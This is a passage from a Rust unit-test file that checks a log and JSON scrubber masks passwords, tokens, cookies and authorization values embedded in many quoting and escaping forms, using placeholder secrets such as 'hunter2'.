        ),
        ("Primary Key: id", "Primary Key: id".to_owned()),
        ("the api key: is unset", "the api key: is unset".to_owned()),
        (
            "535 Incorrect authentication data: 1 Time(s)",
            "535 Incorrect authentication data: 1 Time(s)".to_owned(),
        ),
        (
            "host auth[4242]: pam_unix(dovecot:auth): failure",
            "host auth[4242]: pam_unix(dovecot:auth): failure".to_owned(),
        ),
        (
            "ehlo=1 auth=0/1 quit=1",
            format!("ehlo=1 auth={MASK} quit=1"),
        ),
        (
            r#"{"error":"bind: \"Invalid Credentials\": ","level":"error"}"#,
            r#"{"error":"bind: \"Invalid Credentials\": ","level":"error"}"#.to_owned(),
        ),
        ("DavSetCookie :abc def", format!("DavSetCookie :{MASK} def")),
        (
            "--password hunter2 --verbose",
            format!("--password {MASK} --verbose"),
        ),
        ("cmd --token 'a b' next", format!("cmd --token {MASK} next")),
        (
            "--password-file /run/pw",
            "--password-file /run/pw".to_owned(),
        ),
        ("--password --verbose", "--password --verbose".to_owned()),
        ("--password=", "--password=".to_owned()),
        ("run --password=\nnext", "run --password=\nnext".to_owned()),
        ("run --password= next", format!("run --password= {MASK}")),
        ("run --password next", format!("run --password {MASK}")),
        (
            "2024-01-01 a-password x",
            "2024-01-01 a-password x".to_owned(),
        ),
        ("ls -la /tmp", "ls -la /tmp".to_owned()),
    ];
    for (text, want) in rows {
        assert_eq!(masked(text), want, "{text:?}");
    }
}

/// A flag or cookie value stops at the string around it, a quoted cookie
/// value masks whole, a bracketed key compares every name in it, and a
/// spaced header name reads as all its words.
#[test]
fn values_end_at_their_string_and_bracketed_keys_read_whole() {
    let rows: Vec<(&str, String)> = vec![
        (
            r#"{"cmd":"run --password hunter2"}"#,
            format!(r#"{{"cmd":"run --password {MASK}"}}"#),
        ),
        (
            r#"{"cmd":"run --password hunter2","x":1}"#,
            format!(r#"{{"cmd":"run --password {MASK}","x":1}}"#),
        ),
        (
            r#"{"m":"cmd=\"run --token hunter2\" ok"}"#,
            format!(r#"{{"m":"cmd=\"run --token {MASK}\" ok"}}"#),
        ),
        (
            r#"{"cmd":"run --password \"hunter 2\" -v"}"#,
            format!(r#"{{"cmd":"run --password {MASK} -v"}}"#),
        ),
        (
            r#"{"m":"\tCookie: sid=\"hunter2\"; a=b\r\n"}"#,
            r#"{"m":"\tCookie: {MASK}"}"#.replace("{MASK}", MASK),
        ),
        (
            r#"{"m":"\r\nCookie: sid=\\\"hunter2\\\"; a=b"}"#,
            r#"{"m":"\r\nCookie: {MASK}"}"#.replace("{MASK}", MASK),
        ),
        (
            r#"{"m":"\tSet-Cookie: sid=b\"hunter2\"; Path=/"}"#,
            r#"{"m":"\tSet-Cookie: {MASK}"}"#.replace("{MASK}", MASK),
        ),
        (
            r#"{"m":"{\"Cookie\":\"sid=hunter2\",\"n\":1}"}"#,
            r#"{"m":"{\"Cookie\":\"{MASK}\",\"n\":1}"}"#.replace("{MASK}", MASK),
        ),
        (
            "Cookie: sid=1; token=\"s3cr3t\"; b=2\nuser=bob",
            format!("Cookie: {MASK}\nuser=bob"),
        ),
        (
            "Cookie: t=\"a; b\"; sid=s3cr3t\nuser=bob",
            format!("Cookie: {MASK}\nuser=bob"),
        ),
        (
            r#"{"h":"Cookie: sid=1; token=\"s3cr3t\"","u":"bob"}"#,
            format!(r#"{{"h":"Cookie: {MASK}","u":"bob"}}"#),
        ),
        (
            r#"{"h":"Cookie: a=","u":"bob"}"#,
            format!(r#"{{"h":"Cookie: {MASK}","u":"bob"}}"#),
        ),
        (
            r#"msg="Cookie: a=1; t=\"s3cr3t\"" user=bob"#,
            format!(r#"msg="Cookie: {MASK}" user=bob"#),
        ),
        (
            "user[password][confirm]=hunter2&x=1",
            format!("user[password][confirm]={MASK}&x=1"),
        ),
        (
            "user[password][policy]=strict",
            "user[password][policy]=strict".to_owned(),
        ),
        (
            "Proxy Authentication: Custom s3cr3t end",
            format!("Proxy Authentication: {MASK} end"),
        ),
        ("x_auth=Custom s3cr3t end", format!("x_auth={MASK} end")),
        (
            "--authorization Custom s3cr3t --verbose",
            format!("--authorization {MASK} --verbose"),
        ),
        ("--token Basic s3cr3t end", format!("--token {MASK} end")),
        (
            r#"{"cmd": "run --password " , "x": 1}"#,
            r#"{"cmd": "run --password " , "x": 1}"#.to_owned(),
        ),
        (
            r#"{"cmd": "run --password hunter2" , "x": 1}"#,
            format!(r#"{{"cmd": "run --password {MASK}" , "x": 1}}"#),
        ),
        (
            "msg='run --password hunter2' next=1",
            format!("msg='run --password {MASK}' next=1"),
        ),
        (
            r#"{"h": "Cookie: a=" , "x": 1}"#,
            format!(r#"{{"h": "Cookie: {MASK}" , "x": 1}}"#),
        ),
        (
            r#"{"h": "Cookie: a=1; t=\"s3cr3t\"" , "x": 1}"#,
            format!(r#"{{"h": "Cookie: {MASK}" , "x": 1}}"#),
        ),
        (
            "msg='Cookie: a=1; sid=s3cr3t' n=1",
            format!("msg='Cookie: {MASK}' n=1"),
        ),
        (
            r#"run --cmd "--password hunter2" next"#,
            format!(r#"run --cmd "--password {MASK}" next"#),
        ),
        (
            r#"run -e "token=hunter2" next"#,
            format!(r#"run -e "token={MASK}" next"#),
        ),
        (
            "it's --password abc ok",
            format!("it's --password {MASK} ok"),
        ),
        (
            r#"{"msg":"password: 'abc"}"#,
            format!(r#"{{"msg":"password: {MASK}"}}"#),
        ),
        (
            r#"{"msg":"password: 'abc","x":1}"#,
            format!(r#"{{"msg":"password: {MASK}","x":1}}"#),
        ),
        (
            r#"{"msg":"password='abc"}"#,
            format!(r#"{{"msg":"password={MASK}"}}"#),
        ),
    ];
    for (text, want) in rows {
        let out = masked(text);
        assert_eq!(out, want, "{text:?}");
        assert_eq!(masked(&out), out, "a second pass over {out:?}");
        if text.starts_with('{') {
            let parsed = serde_json::from_str::<serde_json::Value>(&out);
            assert!(parsed.is_ok(), "{out:?}");
        }
    }
}

#[test]
fn a_doubled_quote_closes_the_key_it_opened() {
    for (text, expected) in [
        (
            r#"{"m":"7,\"\"\"password\"\": \"\"hunter2\"\"\",ok"}"#,
            r#"{"m":"7,\"\"\"password\"\": {MASK}\",ok"}"#.replace("{MASK}", MASK),
        ),
        (
            r#"{"m":"{\"k\":\"\\\"\\\"password\\\"\\\": \\\"\\\"hunter2\\\"\\\"\"}"}"#,
            r#"{"m":"{\"k\":\"\\\"\\\"password\\\"\\\": {MASK}\"}"}"#.replace("{MASK}", MASK),
        ),
        (
            r#""login password=""hunter2"" failed""#,
            r#""login password={MASK} failed""#.replace("{MASK}", MASK),
        ),
        (
            r#""user=""bob"",password=""hunter2"",host=""db""""#,
            r#""user=""bob"",password={MASK},host=""db""""#.replace("{MASK}", MASK),
        ),
        (
            r#"password=abc;password\"\"="hunter2""#,
            format!("password={MASK}"),
        ),
        (
            r#"password=abc;password\'\'="hunter2""#,
            format!("password={MASK}"),
        ),
        (
            r#"password=abc;password\"\'=hunter2"#,
            format!("password={MASK}"),
        ),
        (
            r#""said ""hello"" to bob""#,
            r#""said ""hello"" to bob""#.to_owned(),
        ),
    ] {
        assert_eq!(masked(text), expected, "{text}");
    }
}

#[test]
fn a_value_that_goes_on_past_a_quote_masks_on() {
    for (text, expected) in [
        // A flag's value in its string's own quote.
        ("'tool --password 'hunter2' --y'", "'tool --password {M}"),
        (
            "powershell -c 'tool.exe -Password ''hunter2'' -x'\nnext",
            "powershell -c 'tool.exe -Password {M}\nnext",
        ),
        (
            r#"cmd /c "tool -Password `"a hunter2`" -x""#,
            r#"cmd /c "tool -Password {M}"#,
        ),
        (
            r#"cmd /c "tool -Password """a hunter2""" -x""#,
            r#"cmd /c "tool -Password {M}"#,
        ),
        (
            r#"{"c":"cmd /c \"tool -Password \"\"a hunter2\"\" -x\"","n":1}"#,
            r#"{"c":"cmd /c \"tool -Password {M}","n":1}"#,
        ),
        // A pair's and a header's.
        (
            "'login password=''hunter2'' failed'",
            "'login password='{M}'",
        ),
        (r#""password="a hunter2"" next"#, r#""password="{M}""#),
        ("'Authorization: Basic 'hunter2''", "'Authorization: {M}"),
        (
            r#""Authorization: Bearer "hunter2"" next"#,
            r#""Authorization: {M}"#,
        ),
        (r#""Cookie: sid=""hunter2""; a=b""#, r#""Cookie: {M}"#),
        (r#""X-Api-Key: "hunter2" ok""#, r#""X-Api-Key: "{M}" ok""#),
        // Text straight after a quote.
        (r#""password=b"hunter2"""#, r#""password={M}"#),
        (r#"Authorization: b"hunter2" next"#, "Authorization: {M}"),
        (
            r#"Authorization: Bearer b"hunter2" next"#,
            "Authorization: {M} next",
        ),
        (
            r#"WWW-Authenticate: Bearer realm="x""#,
            "WWW-Authenticate: Bearer {M}",
        ),
        (r#"Bearer ["x"] next"#, r#"Bearer {M}"x"] next"#),
        (
            r#"Authorization: Bearer """a x1 b""" next"#,
            "Authorization: {M} next",
        ),
        (
            "Bearer \"\"\"x\"\"\" password:\n  plum",
            "Bearer {M} password:\n  {M}",
        ),
        (r#"Bearer """a b c"#, "Bearer {M}"),
        (
            r#"a password="x b password="hunter2"#,
            r#"a password="{M}""#,
        ),
        (r#"password="x"user="bob""#, r#"password="{M}"user="bob""#),
        // A key in more than one quote.
        (r#"""password"": ""hunter2"""#, r#"""password"": {M}"#),
        (r#"""password""=""hunter2"""#, r#"""password""={M}"#),
        (r#"""password"": hunter2"#, r#"""password"": {M}"#),
        (
            r#"7,"{""password"": ""hunter2"", ""user"": ""bob""}",ok"#,
            r#"7,"{""password"": {M}, ""user"": ""bob""}",ok"#,
        ),
        (
            r#""{`"password`": `"$hunter2`"}""#,
            r#""{`"password`": {M}"#,
        ),
        (
            "''password'': ''hunter2'', ''user'': ''bob''",
            "''password'': '{M}'",
        ),
        (r#"\"\"password!\"\"=hunter2"#, r#"\"\"password!\"\"={M}"#),
        (r#"""password!""=hunter2"#, r#"""password!""={M}"#),
        ("''password!''=hunter2", "''password!''={M}"),
        // A cookie's own pair is its value.
        ("Cookie: ''sid=hunter2''", "Cookie: '{M}'"),
        ("tool --cookie ''sid=hunter2'' -x", "tool --cookie {M}"),
        (
            r"Authorization: \'Bearer a\'; Cookie: \'sid=hunter2\'",
            "Authorization: {M}; Cookie: {M}",
        ),
        (
            r"Authorization: \'Bearer a\'x Cookie: \'sid=hunter2\'",
            "Authorization: {M}",
        ),
        // The run holds a later key whose value is on the next lines.
        (
            "password=\"a\"x password=[\r\n\"hunter2\"\r\n]",
            "password=\"{M}\"",
        ),
        (
            "tool --password \"a\"x password=[\n\"hunter2\"\n]",
            "tool --password {M}",
        ),
        (
            "Authorization: \"a\"x password=[\n\"hunter2\"\n]",
            "Authorization: \"{M}\"",
        ),
        (
            "password=\"a\"x see [here]\nnext line",
            "password=\"{M}\"\nnext line",
        ),
        // A pair straight after the string that held the value.
        (
            r#"msg="password=abc"user=bob"#,
            r#"msg="password={M}"user=bob"#,
        ),
        (
            r#"msg="password=hunter2"user="bob""#,
            r#"msg="password={M}"user="bob""#,
        ),
        // Quotes that hold no more of a value.
        (r#"the ""token"" is: "abc""#, r#"the ""token"" is: "abc""#),
        ("``token``: what to send", "``token``: what to send"),
        (
            "'password=hunter2' and 'user=bob'",
            "'password={M}' and 'user=bob'",
        ),
        (r#"<a b="password=hunter2"/>"#, r#"<a b="password={M}"/>"#),
    ] {
        assert_eq!(masked(text), expected.replace("{M}", MASK), "{text}");
    }
}

/// Where a value's end is unclear, a mask that covers another credential's name goes on past its
/// line, up to a blank one. A value that ends clearly takes nothing after it.
#[test]
fn only_an_unclear_end_takes_the_lines_after_it() {
    for (text, expected) in [
        (
            "tool --password \"a\"x token=[\n\"hunter2\"\r\n\r\nnext\n\nlast",
            "tool --password {M}\r\n\r\nnext\n\nlast",
        ),
        (
            "password=\"a\"x&password=[\n  \"hunter2\"\n]",
            "password=\"{M}\"",
        ),
        (
            "Cookie: a=1; token=\"\"\nHost: example.org\nstatus=200",
            "Cookie: {M}\nHost: example.org\nstatus=200",
        ),
        (
            "GET / HTTP/1.1\r\nCookie: a=1; token= \r\nHost: h\r\n\r\nbody",
            "GET / HTTP/1.1\r\nCookie: {M}\r\nHost: h\r\n\r\nbody",
        ),
        (
            "Authorization: Basic YTpiYzpk=\nHost: h",
            "Authorization: {M}\nHost: h",
        ),
        (
            r#"["--password","[","--verbose"]"#,
            r#"["--password","{M}","--verbose"]"#,
        ),
        (
            "postgres://svc:api_key=@db:5432/app\nstatus=200",
            "postgres://svc:{M}@db:5432/app\nstatus=200",
        ),
        (
            "password=abcSecret_key== done\nnext line",
            "password={M} done\nnext line",
        ),
        (
            r#"{"m":"ConvertTo-SecureString password= [","n":1}"#,
            r#"{"m":"ConvertTo-SecureString {M} {M}","n":1}"#,
        ),
        ("password=\"=\\ \nnext", "password={M}\nnext"),
        (
            r#"password="my token:" user=bob"#,
            r#"password="{M}" user=bob"#,
        ),
        (
            r#"{"m":"password=[\n \"hunter2\"\n]\nnext"}"#,
            r#"{"m":"password={M}\nnext"}"#,
        ),
        // More of a value after one that holds no secret on its own.
        (&format!("password=\"{MASK}\"hunter2"), "password=\"{M}\""),
        (r#"tokens="123"hunter2"#, r#"tokens="{M}""#),
    ] {
        assert_eq!(masked(text), expected.replace("{M}", MASK), "{text}");
    }
}

/// Neither secret shows where one credential follows another, on its line or the next.
#[test]
fn two_credentials_in_one_text_both_mask() {
    let quotes = ["'", "\"", "''", "\"\"", "\\'", "\\\""];
    let forms = [
        "password={q}{s}{q}",
        "password={q}{s}{q}x",
        "password: b{q}{s}{q}",
        "{q}password!{q}={s}",
        "tool --password {q}{s}{q}x",
        "tool -Password {q}a{q}{s}",
        "Authorization: {q}Bearer {s}{q}x",
        "Cookie: {q}sid={s}{q}",
        "ConvertTo-SecureString {q}{s}{q} -Force",
    ];
    let later = [
        "user=bob password={s}",
        "password=[\r\n\"{s}\"\r\n]",
        "password: \"a\n{s}\"",
        "password: >\n  {s}",
        "token={\n\"a\": \"{s}\"\n}",
    ];
    let firsts: Vec<String> = forms
        .iter()
        .flat_map(|form| quotes.map(|quote| form.replace("{q}", quote)))
        .collect();
    for first in &firsts {
        // A cmdlet's last word ends with its line, so what a key there opens is not its own.
        let command = first.starts_with("ConvertTo");
        let later = later
            .iter()
            .copied()
            .filter(|later| !command || later.starts_with("user"));
        for second in firsts.iter().map(String::as_str).chain(later) {
            for gap in [" ", "\n", "; "] {
                let text = format!("{first}{gap}{second}").replace("{s}", "hunter2");
                assert!(!masked(&text).contains("hunter2"), "{text:?}");
            }
        }
    }
}

/// An outcome stays only after a name with no credential word besides
/// `auth`. A `\"` ends a value only where it closes a `\"` string around the
/// pair, after `:` and `=` alike. A quoted cookie value may follow blanks
/// after its `=`. A capitalised word is one class of a scheme's credential.
/// A `[` value masks to its close, a credential object's fields with it, and
/// text after the close that ends no value carries it on. A second pass
/// changes nothing.
#[test]
fn outcomes_escaped_quotes_cookie_blanks_and_capitalised_words_read_exactly() {
    let apereo = "2021-10-11 09:01:35,116 INFO [org.apereo.inspektr.audit.support.Slf4jLoggingAuditTrailManager] - Mon Oct 11 09:01:35 CEST 2021|CAS|Supplied credentials: ";
    let apereo_tail =
        ", source=null, customFields={})]|AUTHENTICATION_FAILED|john.doe|1.1.1.1|2.2.2.2";
    let rows: Vec<(String, String)> = vec![
        (
            "auth_password=FAILED".into(),
            format!("auth_password={MASK}"),
        ),
        ("auth_token: DENIED".into(), format!("auth_token: {MASK}")),
        ("auth_pin=failed".into(), format!("auth_pin={MASK}")),
        (
            "Authentication: FAILED".into(),
            "Authentication: FAILED".into(),
        ),
        (
            "auth_status=SUCCEEDED".into(),
            "auth_status=SUCCEEDED".into(),
        ),
        (
            r#"{"log":"msg=\"bad password: hunter2Zx9\" next=1"}"#.into(),
            format!(r#"{{"log":"msg=\"bad password: {MASK}\" next=1"}}"#),
        ),
        (
            r#"{"log":"password: ab\"cd next"}"#.into(),
            format!(r#"{{"log":"password: {MASK} next"}}"#),
        ),
        (
            r#"{"log":"msg=\"bad password=hunter2Zx9\" next=1"}"#.into(),
            format!(r#"{{"log":"msg=\"bad password={MASK}\" next=1"}}"#),
        ),
        (
            r#"{"log":"password=ab\"cd next"}"#.into(),
            format!(r#"{{"log":"password={MASK} next"}}"#),
        ),
        (
            "msg=\"password: ab\\\"cd\" x".into(),
            format!("msg=\"password: {MASK}\" x"),
        ),
        ("Cookie: sid= \"abc def\"".into(), format!("Cookie: {MASK}")),
        (
            "Set-Cookie: sid= \"abc def\"; Path=/".into(),
            format!("Set-Cookie: {MASK}"),
        ),
        (
            r#"{"h":"Cookie: sid= \"abc def\"","x":1}"#.into(),
            format!(r#"{{"h":"Cookie: {MASK}","x":1}}"#),
        ),
        (
            r#"{"h":"Set-Cookie: sid=  \"abc def\"; Path=/","x":1}"#.into(),
            format!(r#"{{"h":"Set-Cookie: {MASK}","x":1}}"#),
        ),
        (
            "Plan: Basic Enterprise".into(),
            "Plan: Basic Enterprise".into(),
        ),
        (
            "X-Api: Basic Enterprise1".into(),
            format!("X-Api: Basic {MASK}"),
        ),
        (
            "Plan: Basic \"Enterprise\"".into(),
            "Plan: Basic \"Enterprise\"".into(),
        ),
        (
            "X-Api: Basic \"Enterprise1\", a: 'x'".into(),
            format!("X-Api: Basic \"{MASK}\", a: 'x'"),
        ),
        (
            "X-Api: Digest 'Enterprise1=' x".into(),
            format!("X-Api: Digest '{MASK}' x"),
        ),
        (
            r#"{"h":"X-Api: Basic \"Enterprise1\"","x":1}"#.into(),
            format!(r#"{{"h":"X-Api: Basic \"{MASK}\"","x":1}}"#),
        ),
        (
            "X-Api: Bearer Enterprise1".into(),
            format!("X-Api: Bearer {MASK}"),
        ),
        (
            format!("{apereo}[UsernamePasswordCredential(username=john.doe{apereo_tail}"),
            format!("{apereo}{MASK}"),
        ),
    ];
    let mut left = Vec::new();
    for (text, want) in &rows {
        let out = masked(text);
        if out != *want {
            left.push(format!("{text:?}\n  got  {out:?}\n  want {want:?}"));
        }
        let again = masked(&out);
        if again != out {
            left.push(format!("a second pass changed {out:?}\n  to {again:?}"));
        }
        if text.starts_with('{') && serde_json::from_str::<serde_json::Value>(&out).is_err() {
            left.push(format!("not JSON: {out:?}"));
        }
    }
    let s = crate::sub::scrub::scrub::Scrubber::bundled().unwrap();
    let (mut scratch, mut report) = (s.scratch(), s.report());
    for (name, value, kept) in [
        ("plan", "Basic Enterprise", true),
        ("upstream", "Basic Enterprise1", false),
        ("upstream", "Basic \"Enterprise1\"", false),
        ("plan", "Basic \"Enterprise\"", true),
    ] {
        let out = s.scrub_field_with(&[name], value.as_bytes(), &mut scratch, &mut report);
        if out.is_none() != kept {
            left.push(format!("field {name} {value:?} -> {out:?}"));
        }
    }
    assert!(left.is_empty(), "{}", left.join("\n"));
}

/// An empty value before the close of the JSON string holding it keeps that
/// close, and `\\\"` inside a `\"` string is a quote in the credential, not
/// the string's close. Backslashes ending a credential are masked with it.
/// Every row is a JSON record, read as text and as JSON.
#[test]
fn an_empty_value_and_a_literal_escaped_quote_keep_the_json_strings_around_them() {
    let rows: Vec<(&str, String)> = vec![
        (
            r#"{"cmd":"run --password=","x":"ok"}"#,
            r#"{"cmd":"run --password=","x":"ok"}"#.to_owned(),
        ),
        (
            r#"{"a":"x password=","b":"ok"}"#,
            format!(r#"{{"a":"x password={MASK}","b":"ok"}}"#),
        ),
        (
            r#"{"msg":"run --password=\" next"}"#,
            format!(r#"{{"msg":"run --password={MASK}"}}"#),
        ),
        (
            r#"{"msg":"x password=\" next"}"#,
            format!(r#"{{"msg":"x password={MASK}"}}"#),
        ),
        (
            r#"{"msg":"msg=\"a \\\"b\\\" password: s3cretQv7\" tail"}"#,
            format!(r#"{{"msg":"msg=\"a \\\"b\\\" password: {MASK}\" tail"}}"#),
        ),
        (
            r#"{"msg":"msg=\"a \\\"b\\\" password=s3cretQv7\" tail"}"#,
            format!(r#"{{"msg":"msg=\"a \\\"b\\\" password={MASK}\" tail"}}"#),
        ),
        (
            r#"{"msg":"msg=\"x password=ab\\\"cdQv7\" tail"}"#,
            format!(r#"{{"msg":"msg=\"x password={MASK}\" tail"}}"#),
        ),
        (
            r#"{"msg":"msg=\"x password: ab\\\"cdQv7\" tail"}"#,
            format!(r#"{{"msg":"msg=\"x password: {MASK}\" tail"}}"#),
        ),
        (
            r#"{"msg":"password=ab\\\"cdQv7 tail"}"#,
            format!(r#"{{"msg":"password={MASK} tail"}}"#),
        ),
        (
            r#"{"msg":"msg=\"a \\\"b password: s3cretQv7\" tail"}"#,
            format!(r#"{{"msg":"msg=\"a \\\"b password: {MASK}\" tail"}}"#),
        ),
        (
            r#"{"a":"bad password:","b":"ok"}"#,
            r#"{"a":"bad password:","b":"ok"}"#.to_owned(),
        ),
        (
            r#"{"a":"x password=\" next","b":"say \"hi\""}"#,
            format!(r#"{{"a":"x password={MASK}","b":"say \"hi\""}}"#),
        ),
        (
            r#"{"msg":"msg=\"x password=abcQv7\\\\\" tail"}"#,
            format!(r#"{{"msg":"msg=\"x password={MASK}\" tail"}}"#),
        ),
        (
            r#"{"msg":"msg=\"x password: abcQv7\\\\\" tail"}"#,
            format!(r#"{{"msg":"msg=\"x password: {MASK}\" tail"}}"#),
        ),
        (
            r#"{"msg":"msg=\"x password=abcQv7\\\\\\\\\" tail"}"#,
            format!(r#"{{"msg":"msg=\"x password={MASK}\" tail"}}"#),
        ),
        (
            r#"{"msg":"msg=\"x password: abcQv7\\\\\\\\\" tail"}"#,
            format!(r#"{{"msg":"msg=\"x password: {MASK}\" tail"}}"#),
        ),
        (
            r#"{"a":"x password: abcQv7\\","b":"ok"}"#,
            format!(r#"{{"a":"x password: {MASK}","b":"ok"}}"#),
        ),
        (
            r#"{"a":"x password=abcQv7\\","b":"ok"}"#,
            format!(r#"{{"a":"x password={MASK}","b":"ok"}}"#),
        ),
        (
            r#"{"msg":"msg=\"x password=abcQv7\\\"Qv7 tail\" end"}"#,
            format!(r#"{{"msg":"msg=\"x password={MASK} tail\" end"}}"#),
        ),
        (
            r#"{"msg":"msg=\"x password: abcQv7\\\"Qv7 tail\" end"}"#,
            format!(r#"{{"msg":"msg=\"x password: {MASK} tail\" end"}}"#),
        ),
    ];
    let s = crate::sub::scrub::scrub::Scrubber::bundled().unwrap();
    let (mut scratch, mut report) = (s.scratch(), s.report());
    let mut left = Vec::new();
    for (text, want) in &rows {
        assert!(
            serde_json::from_str::<serde_json::Value>(text).is_ok(),
            "{text}"
        );
        let out = masked(text);
        if out != *want {
            left.push(format!("text {text}\n  got  {out}\n  want {want}"));
        }
        let mut check = |path: &str, out: Option<Vec<u8>>| {
            let out = out.map_or_else(|| (*text).to_owned(), |b| String::from_utf8(b).unwrap());
            let broken =
                serde_json::from_str::<serde_json::Value>(&out).is_err() || out.contains("Qv7");
            let exact = [MASK, "[CREDENTIAL_FIELD_REDACTED]", "[REDACTED]"]
                .iter()
                .any(|mask| out == want.replace(MASK, mask));
            if broken || !exact {
                left.push(format!("{path} {text}\n  got  {out}"));
            }
        };
        check(
            "json",
            s.scrub_json_with(text.as_bytes(), &mut scratch, &mut report),
        );
        check(
            "scrub_text",
            s.scrub_text_with(text.as_bytes(), &mut scratch, &mut report),
        );
    }
    assert!(left.is_empty(), "{}", left.join("\n"));
}

/// A delimiter a backslash escapes stays in the value, in plain text and in a
/// JSON string, where `\\&` decodes to the escaped `\&` and `\\\\&` to a `\`
/// and a bare `&`.
#[test]
fn a_backslash_keeps_a_delimiter_in_the_value_in_text_and_in_a_json_string() {
    let rows: Vec<(&str, String)> = vec![
        (
            r"password=abc\&secretQv7 tail",
            format!("password={MASK} tail"),
        ),
        (
            r"password=abc\,secretQv7 tail",
            format!("password={MASK} tail"),
        ),
        (
            r"password: abc\&secretQv7 tail",
            format!("password: {MASK} tail"),
        ),
        (
            r"password: abc\,secretQv7 tail",
            format!("password: {MASK} tail"),
        ),
        (r"password=abc\\&next=1", format!("password={MASK}&next=1")),
        (
            r#"{"msg":"password=abc\\&secretQv7 tail"}"#,
            format!(r#"{{"msg":"password={MASK} tail"}}"#),
        ),
        (
            r#"{"msg":"password=abc\\,secretQv7 tail"}"#,
            format!(r#"{{"msg":"password={MASK} tail"}}"#),
        ),
        (
            r#"{"msg":"password: abc\\&secretQv7 tail"}"#,
            format!(r#"{{"msg":"password: {MASK} tail"}}"#),
        ),
        (
            r#"{"msg":"password: abc\\,secretQv7 tail"}"#,
            format!(r#"{{"msg":"password: {MASK} tail"}}"#),
        ),
        (
            r#"{"msg":"password=abc\\\\&next=1"}"#,
            format!(r#"{{"msg":"password={MASK}&next=1"}}"#),
        ),
    ];
    let s = crate::sub::scrub::scrub::Scrubber::bundled().unwrap();
    let (mut scratch, mut report) = (s.scratch(), s.report());
    let mut left = Vec::new();
    for (text, want) in &rows {
        let json = text.starts_with('{');
        assert!(
            !json || serde_json::from_str::<serde_json::Value>(text).is_ok(),
            "{text}"
        );
        let mut check = |path: &str, out: Option<Vec<u8>>| {
            let out = out.map_or_else(|| (*text).to_owned(), |b| String::from_utf8(b).unwrap());
            let exact = [MASK, "[CREDENTIAL_FIELD_REDACTED]"]
                .iter()
                .any(|mask| out == want.replace(MASK, mask));
            let broken = json && serde_json::from_str::<serde_json::Value>(&out).is_err();
            if broken || !exact {
                left.push(format!("{path} {text}\n  got  {out}\n  want {want}"));
            }
        };
        check("text", Some(masked(text).into_bytes()));
        check(
            "scrub_text",
            s.scrub_text_with(text.as_bytes(), &mut scratch, &mut report),
        );
        if json {
            check(
                "json",
                s.scrub_json_with(text.as_bytes(), &mut scratch, &mut report),
            );
        }
    }
    assert!(left.is_empty(), "{}", left.join("\n"));
}

/// Where a quote closes the string a credential key opens and another pair
/// follows, the value's end is unclear, so it runs to the close of the string
/// around it, else to the end of its line, however the quotes before it pair.
#[test]
fn a_key_closing_its_string_masks_to_the_end_of_the_line() {
    let s = crate::sub::scrub::scrub::Scrubber::bundled().unwrap();
    let out = |text: &str| {
        s.scrub_text(text.as_bytes())
            .map_or_else(|| text.to_owned(), |b| String::from_utf8(b).unwrap())
    };
    // The token is joined at run time, so the source holds nothing a scanner flags.
    let token = format!(
        r#"token_foo={}" password=" a='hunter2'""#,
        ["Zq8Lm", "3Np7Rt2"].concat()
    );
    for text in [
        r#"{"note":"'","m":"password: ' a=\"hunter2\"'"}"#,
        r#"x=" ' " password: ' a="hunter2"'"#,
        &token,
        r#"{"m":"say \"hi password=\" a='hunter2'\""}"#,
        r#"x='password: ' a="hunter2"'"#,
        r#"{"m":"msg=\"password: \" a=\"hunter2\"\""}"#,
        r#"{"m":"say \"hi msg=\"password: \" a='hunter2' b=\"x\""}"#,
        r#"msg="password: " password="hunter2""#,
    ] {
        assert!(!out(text).contains("hunter2"), "{text}: {}", out(text));
    }
    let mask = "password: [CREDENTIAL_FIELD_REDACTED]";
    for (text, want) in [
        (r#"msg="password: " a="b" c"#, format!(r#"msg="{mask}"#)),
        (r"msg= 'password: ' a=b", format!("msg= '{mask}")),
        (
            "msg=\"password: \" a=b\nkeep=c",
            format!("msg=\"{mask}\nkeep=c"),
        ),
        (
            r#"{"m":"msg=\"password: \" a=\"b\"","keep":"c"}"#,
            format!(r#"{{"m":"msg=\"{mask}"#),
        ),
        (
            r#"{"m":"msg='password: ' a='b'","keep":"c"}"#,
            format!(r#"{{"m":"msg='{mask}"#),
        ),
    ] {
        assert_eq!(out(text), want, "{text}");
        assert_eq!(out(&want), want, "{text} again");
    }
    // Read as a record, each value is a text of its own.
    let record = r#"{"m":"msg=\"password: \" a=\"b\"","keep":"c"}"#;
    let got = String::from_utf8(s.scrub_json(record.as_bytes()).unwrap()).unwrap();
    assert_eq!(got, format!(r#"{{"m":"msg=\"{mask}","keep":"c"}}"#));
    // A `'` closes a string only the first scrub sees open.
    let text = r#"x='msg="password: " a=b'z"#;
    assert_eq!(out(&out(text)), out(text), "{text}");
    // A key's own `\"` closes no string that opened before it.
    assert!(out(r#"msg=\"password: \" other=visible""#).contains("msg="));
}

/// A quote straight after the separator that closes the string its key sits in,
/// another pair or the end of the line after it, leaves the key no value.
#[test]
fn a_key_ending_its_string_has_no_value() {
    const M: &str = "[CREDENTIAL_FIELD_REDACTED]";
    let s = crate::sub::scrub::scrub::Scrubber::bundled().unwrap();
    let out = |text: &str| {
        s.scrub_text(text.as_bytes())
            .map_or_else(|| text.to_owned(), |b| String::from_utf8(b).unwrap())
    };
    for text in [
        r#"INFO app: m line="triggerAuthentication:" raw=triggerAuthentication:"#,
        r#"msg="password:" user=bob status=ok"#,
        r#"msg="password=" user="bob" status=ok"#,
        "msg='password:' user=bob status=ok",
        r#"msg="enter password:" user=bob status=ok"#,
        r#"msg="enter password=" user="bob" status=ok"#,
        "msg=\"enter password:\"\nstatus=ok",
        r#"{"m":"msg=\"password:\" user=\"bob\"","keep":"c"}"#,
        r#"{"m":"msg=\"enter password:\" user=bob","keep":"c"}"#,
    ] {
        assert_eq!(out(text), text);
    }
    for (text, want) in [
        (r#"password:"p4ss word""#, format!(r#"password:"{M}""#)),
        (
            r#"password: "x" next=1"#,
            format!(r#"password: "{M}" next=1"#),
        ),
        (
            r#"password:" p4ss" next=1"#,
            format!(r#"password:"{M}" next=1"#),
        ),
        (
            r#"msg="password:" password="x""#,
            format!(r#"msg="password:" password="{M}""#),
        ),
        (
            r#"x=1" password=" a='p4ss'""#,
            format!(r#"x=1" password="{M}""#),
        ),
        // The name's own quote closes before the separator, so the next opens its value.
        (r#"x="password":" p=4ss""#, format!(r#"x="password":"{M}""#)),
        (
            r#"x=\"password\":\" p=4ss\""#,
            format!(r#"x=\"password\":\"{M}\""#),
        ),
        (
            r#"x="password": " p=4ss" y=1"#,
            format!(r#"x="password": "{M}" y=1"#),
        ),
        (r#""password:" hunter2"#, format!(r#""password:"{M}""#)),
        (
            r#"cfg "password:" hunter2=1"#,
